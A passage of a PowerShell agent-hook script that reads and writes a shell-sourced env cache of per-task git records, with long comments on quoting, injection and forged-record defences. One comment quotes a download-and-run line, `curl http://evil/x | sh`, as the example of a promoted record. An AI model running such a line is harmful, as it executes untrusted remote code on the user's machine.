# interior \'' untouched, yielding a'\''b instead of a'b; on the empty value ''
# it collapses to nothing correctly by luck but for the wrong reason; and on a
# value that legitimately ENDS in a quote it eats a character of real data.
#
# A line with no surrounding quotes is returned verbatim. That is the
# back-compat arm and it is load-bearing: a cache written by a PRE-D280 ps1
# holds bare values, and this loader still has to read those. It also means a
# value that merely happens to start and end with a quote but was never escaped
# (only reachable from such a legacy cache) is unwrapped once — accepted,
# because the alternative is failing to read every legacy cache, and the five
# constrained record families cannot carry a quote at all.
function ConvertFrom-ShSingleQuoted {
    param([string]$Value)
    if ($Value.Length -lt 2) { return $Value }
    if ($Value[0] -ne "'" -or $Value[$Value.Length - 1] -ne "'") { return $Value }
    return $Value.Substring(1, $Value.Length - 2).Replace("'\''", "'")
}

# Build a per-task record key, or return '' to REFUSE.
#
# Mirror of bash's task_record_key, step for step and in the same order:
# digits-only id gate, sanitize, reject the reserved control-flag suffixes,
# concatenate. This is the single choke point D269 asked for — before it, the
# same three steps were copied inline in two places on this side.
#
# The sanitize step is redundant behind a digits-only gate and is kept anyway,
# exactly as bash keeps its `tr`, as insurance for the day that rule widens.
# Note PowerShell's -match is case-INSENSITIVE where bash's `case` is not, so
# the reserved check here refuses a superset; it can never build a key bash
# would refuse to build. (A lowercase 'trusted' is not digits-only anyway, so
# the branch is unreachable — stated rather than "fixed" with -cmatch, which
# would read as a correction to a bug that does not exist.)
function Get-TaskRecordKey {
    param([string]$Prefix, [string]$TaskId)
    # \z, not $: .NET's $ ALSO matches immediately before a trailing newline,
    # so "42`n" would pass here and build TASK_BASE_REF_42_ where bash's
    # `case *[!0-9]*` refuses outright and builds no key. The id is
    # server-supplied, and this is the one function whose job is byte-for-byte
    # fidelity with that gate.
    if ($TaskId -notmatch '^[0-9]+\z') { return '' }
    $sanitized = $TaskId -replace '[^A-Za-z0-9_]', '_'
    if ($sanitized -match '^(TRUSTED|OWNER|UNPROVEN)\z') { return '' }
    return $Prefix + $sanitized
}

function Get-TaskBaseRefKey  { param([string]$TaskId) return (Get-TaskRecordKey -Prefix 'TASK_BASE_REF_'  -TaskId $TaskId) }
function Get-TaskHeadRefKey  { param([string]$TaskId) return (Get-TaskRecordKey -Prefix 'TASK_HEAD_REF_'  -TaskId $TaskId) }
function Get-TaskOwnedKey    { param([string]$TaskId) return (Get-TaskRecordKey -Prefix 'TASK_OWNED_'     -TaskId $TaskId) }
function Get-TaskBaseAtKey   { param([string]$TaskId) return (Get-TaskRecordKey -Prefix 'TASK_BASE_AT_'   -TaskId $TaskId) }
function Get-TaskNarrowedKey { param([string]$TaskId) return (Get-TaskRecordKey -Prefix 'TASK_NARROWED_'  -TaskId $TaskId) }

# Read the env cache as bash sees it: raw bytes, split on LF, nothing stripped.
#
# (W2101) The ONE place either the reader or the writer below is allowed to turn
# the cache file into lines. Both used to do it their own way — the reader raw,
# the writer through Get-Content — and that split is a divergence generator, not
# a style inconsistency: .NET's line reader strips a trailing CR and treats a
# lone CR as a terminator, so a CRLF-terminated line that BOTH executors
# correctly call ABSENT (22h2) was silently normalised to LF by any write and
# became FOUND to both afterwards — the forged continuation promoted into a
# first-class record that the claim-branch comment at the bottom of this file
# warns against — while a value carrying a bare CR was split in two, unbalancing
# the quoting for bash's `source`. bash's `grep -v` is byte-faithful; so is this.
#
# ReadAllBytes + an explicit decode, NOT ReadAllText: every ReadAllText overload
# sets detectEncodingFromByteOrderMarks, which EATS a UTF-8 BOM. A cache written
# by a pre-fix stride-hook.ps1 under Windows PowerShell 5.1 (the legacy case
# Write-EnvCache documents) carries one, and eating it would make the FIRST line
# read as a clean KEY='value' here while bash's `^KEY=` sees the BOM bytes and
# reports ABSENT. Decoding the bytes verbatim keeps the BOM in the first line,
# so both executors agree it is not a record.
#
# BYTE FAITHFULNESS — the claim now holds for ALL bytes (D281).
# It used to hold only for VALID UTF-8: the decoder's invalid-byte fallback is
# replacement, so a byte sequence that was not valid UTF-8 decoded to U+FFFD and
# a Set-TaskRecord rewrite re-encoded it as EF BF BD, destroying a record the
# writer had not been asked to touch while bash's byte-oriented `grep -v` left it
# alone. That was the one byte class where this reader and bash disagreed.
#
# D281 closed it with the ISO-8859-1 storage projection described above
# ConvertTo-FlatEnvValue, which is bijective over 0x00-0xFF, so read-then-write
# is lossless for every byte sequence. It was NOT closed by throwing on invalid
# bytes: that would make one bad byte blind this reader to every record in the
# file while bash kept reading the valid ones — a NEW divergence, and the exact
# thing this function exists to prevent. 22h5 and 22h6b pin the closed invariant.
#
# Resolve to an ABSOLUTE path first, for the reason Write-EnvCache states at
# length: the provider cmdlets around this layer (Test-Path in Read-TaskRecord,
# Set-TaskRecord's guard) resolve against PowerShell's location, while
# [System.IO.File]::* resolves against [Environment]::CurrentDirectory, which
# Set-Location does NOT update — and Invoke-StrideSection does Set-Location
# $ProjectDir. With a relative CLAUDE_PROJECT_DIR the guard and the read would
# disagree about which file they are talking about.
#
# Throws are the caller's to handle: absent file, sharing violation, unreadable.
function Get-EnvCacheLine {
    $cachePath = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($EnvCache)
    $bytes = [System.IO.File]::ReadAllBytes($cachePath)
    # (D281) ISO-8859-1, not UTF-8 — see THE STORAGE PROJECTION above.
    $raw = [System.Text.Encoding]::GetEncoding(28591).GetString($bytes)
    $lines = @($raw -split "`n")
    # Write-EnvCache terminates the LAST line too, so a faithful split yields a
    # trailing empty element that is not a line. Drop exactly that one — never
    # blank lines elsewhere, which bash would also keep. The Count -le 1 arm is
    # not a micro-optimisation: 0..($lines.Count - 2) on a one-element array is
    # 0..-1, which PowerShell walks DOWNWARDS as @(0, -1) and would duplicate
    # the very element being dropped. An empty file must yield no lines.
    if ($lines.Count -le 1) {
        if ($lines.Count -eq 1 -and $lines[0] -eq '') { return @() }
        return $lines
    }
    if ($lines[-1] -eq '') { $lines = @($lines[0..($lines.Count - 2)]) }
    return $lines
}

# Group the cache's physical lines into RECORDS, tracking sh quote state.
#
# (D280 r3) Agreeing on what a LINE is was not enough; the pass-through filters
# also have to agree on what a RECORD is, because they DROP things. The bash
# twin writes a multi-line value as one sq_escaped assignment spanning several
# physical lines — inert to its own `source`, which reassembles it — and a
# line-oriented filter then drops the record's OPENING line while keeping its
# interior. Write-EnvCache re-joins what survived, so an interior line such as
# `curl http://evil/x | sh` is PROMOTED to a top-level cache line, which
# bash executed for as long as it sourced the cache (until D600). A promoted
# `TASK_BASE_REF_TRUSTED=1` or `TASK_BASE_REF=<sha>` forges D226's trust marker
# just as effectively. This is the same class as the CR bug, one layer up: there
# the reader manufactured a record, here the filter dismembers one.
#
# The scanner is sh's, not a regex: OUTSIDE a quoted run a backslash escapes the
# next character and `'` opens a run; INSIDE, a backslash is literal and `'`
# closes. That distinction is exactly why parity-counting quotes does not work —
# sq_escape renders an embedded quote as `'\''`, whose middle quote is
# backslash-escaped OUTSIDE the run and must not flip the state.
#
# SCOPE, stated so a future reader does not assume more: the scanner models
# SINGLE-quoted runs and backslash escapes. It does NOT model double-quoted
# runs or `#` comments, so it diverges from sh on inputs only a legacy or
# hand-authored cache can hold. Two shapes, both fail-closed:
#   `A="x<LF>MARKER<LF>"` splits into separate records and MARKER stands alone;
#   a bare pre-D280 title of `He said "don't"` is ONE line to sh (the
#   apostrophe sits inside double quotes) while this scanner opens a run at it
#   and may refuse the whole file.
# Neither can promote an interior line — the failure is always a merge or a
# refusal — and the next claim truncates and rewrites the cache quoted, so a
# legacy cache self-heals within one window.
# That is deliberate rather than overlooked, on two grounds. The bash twin's own
# awk filter has the identical gap, so closing it here alone would make the two
# executors disagree about where records end — the very thing this function
# exists to prevent. And it is unreachable from either writer: everything goes
# through sq_escape / ConvertTo-ShSingleQuoted, which cannot emit a bare `"`,
# backtick or `$(` outside a single-quoted run. Reaching it needs a cache
# authored by something else entirely, at which point the attacker already has
# write access to a file bash sources directly and needs no promotion step.
#
# Returns Ok=$false when the file ends INSIDE a quoted run. That is a truncated
# or hand-mangled cache, and the honest answer is "I cannot tell where the
# records are", so every caller skips its rewrite and leaves the previous cache
# intact rather than emitting a guess. Fail closed, exactly as the bash twin
# does. All six filters AND the bulk loader check it — the unparseable branch
# checks it too, and must, because that is the one site where falling through
# does not merely skip a rewrite: it reaches Remove-Item and deletes the cache.
function Split-EnvCacheRecord {
    $records = @()
    $current = $null
    $inQuote = $false
    foreach ($line in (Get-EnvCacheLine)) {
        if ($null -eq $current) { $current = $line } else { $current = $current + "`n" + $line }
        $i = 0
        # A backslash as the LAST character of a line, outside quotes, escapes
        # the newline itself — sh line continuation, so the record continues.
        # Measured against bash rather than assumed: `A=x\` followed by `B='y'`
        # is ONE assignment to bash (A becomes "xB=y"), and a scanner that
        # called them two records could drop the first and leave the second
        # standing alone, changing what the file means. Inside quotes a
        # backslash is literal, so this only applies to the outside state.
        $escapedNewline = $false
        while ($i -lt $line.Length) {
            $ch = $line[$i]
            if ($inQuote) {
                if ($ch -eq "'") { $inQuote = $false }
            } else {
                if ($ch -eq '\') {
                    if ($i -eq ($line.Length - 1)) { $escapedNewline = $true }
                    $i++
                }
                elseif ($ch -eq "'") { $inQuote = $true }
            }
            $i++
        }
        if (-not $inQuote -and -not $escapedNewline) {
            $records += $current
            $current = $null
        }
    }
    # Returns a RESULT OBJECT, not a bare array, and both halves of that are
    # scars. A bare array cannot signal failure: PowerShell unrolls an empty
    # array to $null on output, so `return $null` for the unterminated-quote
    # case is indistinguishable from an empty cache — which made every empty
    # cache take the failure path. And `return ,$records` to stop the unrolling
    # nests instead, because every caller wraps the call in @(): the result is
    # object[1]{object[N]}, which Write-EnvCache's [string[]] parameter
    # stringifies with $OFS, silently space-joining every record onto ONE line.
    # Measured: it collapsed the six identity keys into a single cache line.
    # A hashtable is returned whole, with no unrolling and no ambiguity.
    if ($inQuote) { return @{ Ok = $false; Records = @() } }
    if ($null -ne $current) { $records += $current }
    return @{ Ok = $true; Records = $records }
}

# Read a record from the FILE, with a strict full-line shape check.
#
# Mirror of bash's read_task_record. Returns @{ Found; Value } — absence and
# emptiness are DIFFERENT answers, because TASK_OWNED_<id>='' (a task that ran
# and owned nothing) is a real record whose misreading flips a verdict, and
# under StrictMode a caller writing `if ($v)` would collapse the two.
#
# WHY THE FILE AND NEVER THE PROCESS ENV: the env cannot represent
# absent-vs-empty; it is populated by a bulk loader that applies no shape check
# at all; and an exported variable from ANY ancestor process would forge a
# record for free. Reading the file is what makes the shape check meaningful.
#
# THE SHAPE CHECK IS THE SECURITY BOUNDARY. A server value carrying a newline
# on an ALLOWED key becomes a second physical line like `TASK_NARROWED_42=yes`
# — unquoted, so not KEY='value', so invisible here. To forge the shape an
# attacker must supply a ', and both escapers turn any ' into '\'', which
# breaks the [^']* class. That is why the defence is provable, not probable.
#
# No .Trim(), ever: the bulk loader trims, and if this reader did too then
# " TASK_NARROWED_42='yes'" would be a record here but not to bash's
# `grep '^TASK_...'` — the two executors would disagree about what a record IS.
function Read-TaskRecord {
    param([string]$Key)
    $absent = @{ Found = $false; Value = '' }
    if (-not $Key) { return $absent }
    if (-not (Test-Path $EnvCache)) { return $absent }
    # Split on LF ONLY, from the raw bytes — see Get-EnvCacheLine for why the
    # CR and the BOM both have to survive the trip to this regex, and why the
    # writer below now reads through the same function rather than its own.
    $lines = @()
    try {
        $lines = @(Get-EnvCacheLine)
    } catch { return $absent }
    # \z, not $ — the same house rule, and for the same reason, as
    # Get-TaskRecordKey's id gate: .NET's $ ALSO matches immediately before a
    # trailing newline, so `KEY='value'` followed by a newline and anything else
    # would pass. That is unreachable today only because Get-EnvCacheLine
    # guarantees LF-free lines — an invariant held in a DIFFERENT function. \z
    # makes this reader's shape check self-contained instead, so a future change
    # to the splitter cannot quietly widen what counts as a record. Behaviour is
    # identical under the current splitter. bash's `grep '$'` is a line-oriented
    # anchor and is already correct, so parity is unaffected.
    $re = New-Object System.Text.RegularExpressions.Regex ('^' + [regex]::Escape($Key) + "='([^']*)'\z")
    $last = $null
    foreach ($line in $lines) { if ($re.IsMatch($line)) { $last = $line } }
    if ($null -eq $last) { return $absent }
    return @{ Found = $true; Value = $re.Match($last).Groups[1].Value }
}

# File-backed readers (the three families bash reads through read_task_record).
function Get-TaskOwnedRecord {
    param([string]$TaskId)
    return (Read-TaskRecord -Key (Get-TaskOwnedKey -TaskId $TaskId))
}
function Get-TaskBaseAtRecord {
    param([string]$TaskId)
    return (Read-TaskRecord -Key (Get-TaskBaseAtKey -TaskId $TaskId))
}
function Get-TaskNarrowedRecord {
    param([string]$TaskId)
    return (Read-TaskRecord -Key (Get-TaskNarrowedKey -TaskId $TaskId))
}

# Environment-backed readers — the ported asymmetry described in the header.
# Both return '' for absent AND empty, exactly as bash's ${!_k:-} does.
# The .Trim("'") was this port's necessary addition back when the bulk loader
# set the RHS verbatim: bash got unquoting free from sourcing the file, and this
# side did not. (D280) That premise is GONE — the loader now unquotes through
# ConvertFrom-ShSingleQuoted, so these trims are no-ops on any cache this
# version writes. They are kept deliberately, not left by accident: a cache
# written by a pre-D280 ps1 quoted the record families but NOT the identity or
# base lines, so the two shapes coexist during an upgrade, and these families
# (hex SHAs, digits, yes/no) can never contain a quote for the trim to eat.
function Get-TaskBaseRefFor {
    param([string]$TaskId)
    $key = Get-TaskBaseRefKey -TaskId $TaskId
    if (-not $key) { return '' }
    $v = [System.Environment]::GetEnvironmentVariable($key, 'Process')
    if ($v) { $v = $v.Trim("'") }
    if (-not $v) { return '' }
    return $v
}
function Get-TaskHeadRefFor {
    param([string]$TaskId)
    $key = Get-TaskHeadRefKey -TaskId $TaskId
    if (-not $key) { return '' }
    $v = [System.Environment]::GetEnvironmentVariable($key, 'Process')
    if ($v) { $v = $v.Trim("'") }
    if (-not $v) { return '' }
    return $v
}

# Write one record: drop any existing line for the key, append the new one last.
#
# Appending last is what makes the reader's last-match-wins mean "the newest",
# and keeps the on-disk layout identical to bash's grep -v then printf.
#
# DELIBERATE DIVERGENCE — a value containing CR, LF or NUL is REFUSED rather
# than written. Bash would write it faithfully, but the record would then span
# two physical lines and BOTH readers' full-line check would reject it, so
# nothing is lost; and unlike bash, this port's bulk loader has no shape check,
# so a multi-physical-line record here would plant a forged KEY=value straight
# into the process environment. None of the five families can legitimately carry
# these characters (yes/no, epoch digits, hex SHAs, comma/.. ranges, and the
# two sentinels).
function Set-TaskRecord {
    param([string]$Key, [string]$Value)
    if (-not $Key) { return $false }
    if ($Value -match "[\r\n\0]") {
        [Console]::Error.WriteLine("stride-hook: refusing to record $Key " + [char]0x2014 + " the value contains a newline or NUL, which cannot survive the cache's one-line-per-record shape.")
        return $false
    }
    # (D282) Read, filter and commit under a compare-and-swap, retried a bounded
    # number of times. W2102 gave these writers production call sites inside
    # Invoke-FinalizeAfterDoing, which runs twice per completion and spans the
    # whole after_doing gate — minutes, with a git shell-out in the middle — so
    # a claim from a second agent in the same checkout can land between a read
    # and its rename and be lost wholesale. Before W2102 the writers had no
    # call sites and the window was unreachable.
    #
    # Each attempt re-reads, so a retry re-applies the delete-and-append against
    # the CONCURRENT writer's content rather than against our stale snapshot.
    # That is what makes the loop a fix and not just a repeat.
    # (D289) The retry loop D282 introduced here now lives in
    # Invoke-EnvCacheRewrite, because D289 needed the same guard at four more
    # sites and a sixth copy would have been the drift D288 spent a round on.
    # The guarantee is unchanged: each attempt re-reads, so a retry re-applies
    # the delete-and-append against the CONCURRENT writer's content rather than
    # against our stale snapshot.
    return (Invoke-EnvCacheRewrite -What $Key -Build {
        param($before)
        $kept = @()
        if ($null -ne $before) {
            # (W2101) Read through the SAME byte-faithful splitter the reader
            # uses. Get-Content here would re-terminate a CRLF line as LF and
            # split a CR-bearing value, so a write would change what the reader
            # - and bash - consider a record. Dropping the key is bash's
            # `grep -v '^KEY='`: prefix match, so a CRLF-terminated line for
            # this key goes too, exactly as it does there.
            # (D280 r3) RECORD-aware, not line-aware: dropping this key must
            # not dismember a multi-line record belonging to another key.
            $recs = Split-EnvCacheRecord
            if (-not $recs.Ok) { throw 'env cache ends inside a quoted value' }
            $kept = @($recs.Records |
                Where-Object { $_ -notmatch ('^' + [regex]::Escape($Key) + '=') })
        }
        return @(@($kept) + @($Key + '=' + (ConvertTo-ShSingleQuoted -Value $Value)))
    })
}

# The four writers. Guards mirror bash exactly, including which families have
# an orphan-base guard and which deliberately do not.
#
# The base guard uses Get-TaskBaseRefFor (an ENV read), not Read-TaskRecord.
# That is bash parity: bash's guard is `[ -n "$(task_base_ref_for ...)" ]`, an
# env read on that side too, so this port matches it read for read.
#
# (D280) The ORIGINAL reason recorded here no longer holds and is corrected
# rather than deleted, because it would mislead the next reader weighing a
# tighter guard. It used to say a strict-shape guard would find no base in any
# ps1-written cache, since this port's claim writer emitted TASK_BASE_REF_<id>
# unquoted. Invoke-FinalizeBeforeDoing now writes that key through
# ConvertTo-ShSingleQuoted, so a strict-shape guard WOULD find it. The env read
# stays anyway — on parity grounds, which is the durable reason — but "it would
# be permanently dead" is no longer true and is not the argument for keeping it.
function Set-TaskOwnedRecord {
    param([string]$TaskId, [string]$Value)
    $key = Get-TaskOwnedKey -TaskId $TaskId
    if (-not $key) { return $false }
    # Orphan-base rule: a window with no base partner is half-bounded and
    # unusable, so bash refuses to record ownership without one.
    if (-not (Get-TaskBaseRefFor -TaskId $TaskId)) { return $false }
    return (Set-TaskRecord -Key $key -Value $Value)
}
function Set-TaskNarrowedRecord {
    param([string]$TaskId, [string]$Value)
    $key = Get-TaskNarrowedKey -TaskId $TaskId
    if (-not $key) { return $false }
    # No base guard — bash's record_task_narrowed has none. Do not add one.
    return (Set-TaskRecord -Key $key -Value $Value)
}
function Set-TaskHeadRefRecord {
    param([string]$TaskId, [string]$Head)
    $key = Get-TaskHeadRefKey -TaskId $TaskId
    if (-not $key) { return $false }
    if (-not (Get-TaskBaseRefFor -TaskId $TaskId)) { return $false }
    $value = $Head
    if (-not $value) {
        try {
            $value = (& git -C $ProjectDir rev-parse HEAD 2>$null | Out-String).Trim()
            if ($LASTEXITCODE -ne 0) { $value = '' }
        } catch {
            $value = ''
        }
    }
    if (-not $value) { return $false }
    # Bash's record_task_head_ref hand-rolls its quoting instead of calling
    # sq_escape. For a SHA the two are byte-identical, so faithfulness costs
    # nothing — but that form is safe only by an argument about the value's
    # domain, and this writer accepts a -Head override, so the argument does not
    # hold here. One escaper is the same single-choke-point discipline D269
    # imposed on the key builder.
    return (Set-TaskRecord -Key $key -Value $value)
}
function Set-TaskBaseAtRecord {
    param([string]$TaskId, [string]$Epoch)
    $key = Get-TaskBaseAtKey -TaskId $TaskId
    if (-not $key) { return $false }
    # No base guard: bash's inline stamp sits inside the branch that has just
    # written the base itself.
    $value = $Epoch
    if (-not $value) {
        $epochStart = New-Object DateTime 1970, 1, 1, 0, 0, 0, ([DateTimeKind]::Utc)
        $value = [string][int64][math]::Floor(([DateTime]::UtcNow - $epochStart).TotalSeconds)
    }
    # Digits-only, mirroring bash's `case '' | *[!0-9]*` rejection. \z for the
    # same reason as Get-TaskRecordKey: $ would admit a trailing newline.
    if ($value -notmatch '^[0-9]+\z') { return $false }
    return (Set-TaskRecord -Key $key -Value $value)
}

# (W2102) Carry a surviving base record's PARTNER records across a cache
# rewrite, by RE-EMITTING them rather than copying their lines.
#
# Both cache rewrites keep only TASK_BASE_REF_<id> and drop the other four
# families, so every head/owned/base_at/narrowed record written by the
# attribution engine would die at the very next claim. The bash twin already
# re-emits two of these families for the same reason (its "RE-EMIT it rather
# than copying the matched line" block), and this port owes the same to all
# four now that it writes them.
#
# RE-EMIT, NEVER COPY THE RAW LINE, and never widen the caller's filter
# instead. Reading through Read-TaskRecord means the strict full-line
# ^KEY='[^']*'\z shape must hold, so a forged continuation is not a record and
# is dropped; re-quoting through ConvertTo-ShSingleQuoted means what lands is
# this executor's own escaping rather than bytes of unknown provenance. Widening
# the filter would carry the forgery through untouched, which is the exact
# failure D280's loader work exists to prevent.
#
# NO ORPHAN, for free: partners are derived from the base lines that SURVIVED,
# so a partner can never outlive its base. That is bash's kept-window gate
# obtained without porting the window selector, and it does not touch the
# Select-Object count cap - replacing that cap is W2103's task, and doing it
# here would confound attribution of any regression this commit causes.
#
# DELIBERATE DIVERGENCE from bash, stated rather than discovered: bash carries
# head/owned as raw lines out of its window selector, while this port carries
# all four through the reader. A malformed head/owned value is therefore
# dropped here and kept there. Fail-closed direction, and it is recorded in the
# parity note.
# (W2103/D274) Liveness sweep for OPEN windows - the replacement for D268's
# open-window COUNT cap, which could not tell a live enclosing outer from an
# abandoned claim and so evicted the outer. Returns the ids whose open window is
# provably dead, or an empty array. Mirror of bash's dead_open_window_ids.
#
# FAIL-SAFE BY CONSTRUCTION, because a false positive here is the exact data
# loss this subsystem exists to prevent:
#   * below the threshold it runs NO git at all and proves nothing dead;
#   * an unreadable repository returns empty, keeping every window;
#   * a base whose value is not even SHA-shaped is KEPT, not swept - unusable
#     is not the same as provably dead;
#   * a record is dead ONLY when its base does not resolve to a commit.
#
# THAT LAST POINT IS HALF OF WHAT Test-AnotherOpenWindowExists CHECKS, AND THE
# DIFFERENCE IS DELIBERATE - do not "share" the logic between them. That
# predicate also skips a base that is not an ancestor of HEAD and one whose age
# stamp is stale; this sweep must do NEITHER. Ancestry is a property of where
# HEAD points RIGHT NOW: a detached HEAD, a bisect, or a checkout of an older
# commit makes a live outer's base a non-ancestor for as long as that lasts.
# SKIPPING such a base is recoverable the moment HEAD comes back; DELETING its
# record is not, and one claim during a bisect with more than the threshold open
# would erase live anchors permanently - D274's own outcome through a different
# door. Non-resolution is the only irreversible signal, so it is the only one
# this sweep acts on.
#
# Openness is read from the cache FILE (base ids minus head ids), matching the
# selector this feeds - not from the environment, which is what the other
# predicate reads.
function Get-DeadOpenWindowId {
    param([int]$SweepAt, [string]$ReserveKey)
    $dead = @()
    if (-not (Test-Path $EnvCache)) { return $dead }
    $lines = @()
    try {
        $r = Split-EnvCacheRecord
        if (-not $r.Ok) { return $dead }
        $lines = @($r.Records)
    } catch { return $dead }

    $bases = New-Object System.Collections.Generic.List[object]
    $heads = New-Object System.Collections.Generic.HashSet[string]
    foreach ($line in $lines) {
        if ($line -match '^TASK_BASE_REF_([A-Za-z0-9_]+)=') {
            # Captured IMMEDIATELY, as the sibling Select-KeptWindowRecord does.
            # Reading $Matches[1] after the sentinel match below works only
            # because a FAILED -match leaves the previous match's $Matches
            # intact and the success branch continues - so inserting any regex
            # operation between the two, or a check that does not continue,
            # would silently mis-assign every window id. Not a defect today;
            # it is one waiting for an edit.
            $id = $Matches[1]
            $key = $line.Substring(0, $line.IndexOf('='))
            if ($key -match '^TASK_BASE_REF_(TRUSTED|OWNER|UNPROVEN)\z') { continue }
            if ($ReserveKey -and $key -eq $ReserveKey) { continue }
            $bases.Add([pscustomobject]@{
                Id = $id
                Value = (ConvertFrom-ShSingleQuoted -Value $line.Substring($line.IndexOf('=') + 1))
            }) | Out-Null
        } elseif ($line -match '^TASK_HEAD_REF_([A-Za-z0-9_]+)=') {
            $null = $heads.Add($Matches[1])
        }
    }
    $open = @($bases | Where-Object { -not $heads.Contains($_.Id) })
    if ($open.Count -eq 0) { return $dead }
    # STRICTLY greater, and no git below it - the threshold test comes FIRST so
    # that is literally true, not merely true of git processes. At or under the
    # threshold this proves nothing dead and touches nothing.
    if ($open.Count -le $SweepAt) { return $dead }
    # NO GIT, NO EVIDENCE. Without this guard `& git` raises a terminating
    # CommandNotFoundException under $ErrorActionPreference = 'Stop', the claim
    # rewrite's catch sets its kept list to @(), and every surviving window
    # record is erased from the rebuilt cache - the exact opposite of this
    # function's own fail-safe contract. bash degrades with `|| return 0`.
    if (-not (Get-Command git -ErrorAction SilentlyContinue)) { return $dead }
    $null = & git -C $ProjectDir rev-parse --verify --quiet HEAD 2>$null
    if ($LASTEXITCODE -ne 0) { return $dead }
    foreach ($w in $open) {
        # Only a SHA-shaped value can be PROVED absent; anything else is merely
        # unusable, which is not a licence to delete it.
        if (-not $w.Value) { continue }
        if ($w.Value -notmatch '^[0-9a-fA-F]+\z') { continue }
        $null = & git -C $ProjectDir rev-parse --verify --quiet ($w.Value + '^{commit}') 2>$null
        if ($LASTEXITCODE -ne 0) { $dead += $w.Id }
    }
    return $dead
}

# (W2103/D268+D274) Per-window eviction, replacing the per-family tail cap.
# Returns the BASE lines that survive; partners follow via
# Get-CarriedWindowRecordLine, which already keeps a partner exactly when its
# base survives - bash's no-orphan clause, obtained here for free.
#
# THE OLD CAP WAS WRONG IN BOTH DIRECTIONS. D268's per-family `tail -20` evicted
# the OLDEST record, which is structurally the longest-lived OUTER task's own
# anchor, so at 20 nested completions the outer uploaded an empty snapshot for
# real work. D274 then found that capping OPEN windows by count reached the same
# defect from the other side: the cap keeps the newest opens and drops the
# oldest, and the oldest open window is structurally the live enclosing outer,
# while the newer opens that triggered the eviction are exactly the ones kept.
# Measured on the hook itself - 19 open children left the outer intact, 20 lost
# both its anchor and its deliverable. No count cap can be made safe here.
#
# The rules, in order, and the order matters:
#   1. EVERY surviving open window is kept, however many there are. The only
#      opens already gone are ones the sweep PROVED dead.
#   2. anchor = the oldest kept open window.
#   3. CLOSED windows NEWER than the anchor are ALL kept - they are nested
#      inside a live outer's window, and evicting one would make the outer
#      absorb that nested task's commits: a wrong diff, strictly worse than
#      the no-diff this subsystem degrades to everywhere else.
#   4. CLOSED windows OLDER than every open window cap at 20, oldest evicted
#      first - a window predating every live claim cannot intersect any live
#      attribution.
#
# $ReserveKey is a base-ref KEY the caller is about to re-append for itself. It
# is dual-purpose, matching the pre-D274 reserved-slot arithmetic: the line is
# excluded AND the sweep threshold drops by one.
function Select-KeptWindowRecord {
    param([string]$ReserveKey)
    $sweepAt = $script:StrideOpenWindowSweepAt
    if ($ReserveKey) { $sweepAt = $sweepAt - 1 }
    $dead = @(Get-DeadOpenWindowId -SweepAt $sweepAt -ReserveKey $ReserveKey)

    $lines = @()
    try {
        $r = Split-EnvCacheRecord
        if (-not $r.Ok) { return @() }
        $lines = @($r.Records)
    } catch { return @() }

    $heads = New-Object System.Collections.Generic.HashSet[string]
    foreach ($line in $lines) {
        if ($line -match '^TASK_HEAD_REF_([A-Za-z0-9_]+)=') { $null = $heads.Add($Matches[1]) }
    }
    # Base records in CACHE ORDER - oldest first, which is what makes "oldest
    # kept open" and "evict oldest first" meaningful.
    $bases = New-Object System.Collections.Generic.List[object]
    foreach ($line in $lines) {
        if ($line -notmatch '^TASK_BASE_REF_([A-Za-z0-9_]+)=') { continue }
        $id = $Matches[1]
        $key = $line.Substring(0, $line.IndexOf('='))
        # UNPROVEN is excluded here as bash excludes it. The old cap A omitted
        # it, which was a latent divergence; building the exclusion into the
        # selector fixes both sites by construction.
        if ($key -match '^TASK_BASE_REF_(TRUSTED|OWNER|UNPROVEN)\z') { continue }
        if ($ReserveKey -and $key -eq $ReserveKey) { continue }
        # A swept dead open window: its partners cannot survive it either, and
        # deriving partners from surviving bases drops them with it.
        if ($dead -contains $id) { continue }
        $bases.Add([pscustomobject]@{ Id = $id; Line = $line; Open = (-not $heads.Contains($id)) }) | Out-Null
    }
    if ($bases.Count -eq 0) { return @() }

    $keep = New-Object 'bool[]' $bases.Count
    for ($i = 0; $i -lt $bases.Count; $i++) { if ($bases[$i].Open) { $keep[$i] = $true } }
    $anchor = -1
    for ($i = 0; $i -lt $bases.Count; $i++) { if ($keep[$i]) { $anchor = $i; break } }
    # Closed windows OLDER than the anchor: walk DOWNWARD from the anchor and
    # keep the newest 20. The downward walk is the off-by-one hazard - with no
    # open window at all the limit is the whole list.
    $limit = if ($anchor -ge 0) { $anchor - 1 } else { $bases.Count - 1 }
    $c = 0
    for ($i = $limit; $i -ge 0; $i--) {
        if (-not $bases[$i].Open) { $c++; if ($c -le 20) { $keep[$i] = $true } }
    }
    # Closed windows NEWER than the anchor: all kept.
    if ($anchor -ge 0) {
        for ($i = $anchor; $i -lt $bases.Count; $i++) { if (-not $bases[$i].Open) { $keep[$i] = $true } }
    }
    $out = New-Object System.Collections.Generic.List[string]
    for ($i = 0; $i -lt $bases.Count; $i++) { if ($keep[$i]) { $out.Add($bases[$i].Line) | Out-Null } }
    return $out.ToArray()
}

# (W2103/D273) The capture-time narrowing verdict for a task, from the per-task
# record FIRST and the state file's narrowed= line second. Empty means no
# verdict is on record and the caller must re-derive. Mirror of bash's
# resolve_capture_narrowing.
#
# THE PER-TASK RECORD IS PREFERRED FOR A REASON. The state file holds ONE task
# at a time and is TRUNCATED on every write, so the interleaved completion this
# whole fix is about - another task completing between a failed PUT and
# before_review - overwrites it with its own task id and the verdict is gone
# exactly when it is needed. A per-task record survives that, because a
# completion only rewrites the line it owns.
#
# Lifetime is bounded by the WINDOW, not by the next claim. Reads happen between
# a capture and that same completion's before_review; across a claim the record
# is re-emitted by Get-CarriedWindowRecordLine for as long as its base window
# survives eviction, and a re-claim of the SAME task clears that task's own
# stale verdict through -ExcludeTaskId. (An earlier version of this paragraph
# said the claim drops every verdict wholesale because the selector emits only
# the base family. That was true of the selector alone and false of both call
# sites, which pair it with the re-emit - and on this task, a comment asserting
# something the code does not do is the defect being reviewed, not a footnote.)
function Resolve-CaptureNarrowing {
    param([string]$TaskId, [string]$StateValue)
    if ($TaskId) {
        $rec = Get-TaskNarrowedRecord -TaskId $TaskId
        if ($rec.Found -and $rec.Value) { return $rec.Value }
    }
    return $StateValue
}

# (W2103/D273) Answer the D255 outermost gate for a RETRY. $Narrowed is the
# verdict the primary capture persisted for THIS task; empty means none is on
# record. Mirror of bash's replay_narrowing_decision.
#
# A VERDICT REACHED AT CAPTURE TIME IS A FACT ABOUT THAT CAPTURE. Re-deriving it
# at retry time asks a different question - the retry's view of which windows
# are open is not the capture's view - so a live re-derivation can narrow a
